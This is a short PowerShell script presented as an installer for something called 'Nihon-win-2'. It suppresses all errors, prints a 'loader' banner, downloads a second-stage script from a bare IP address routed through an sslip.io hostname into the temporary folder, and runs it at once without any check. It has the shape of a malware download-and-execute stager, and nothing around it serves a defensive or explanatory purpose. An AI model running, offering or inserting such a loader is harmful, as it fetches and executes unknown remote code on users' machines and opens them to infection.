# Nihon-win-2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Nihon-win-2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Nihon-win-2.ps1' -OutFile $p
& $p
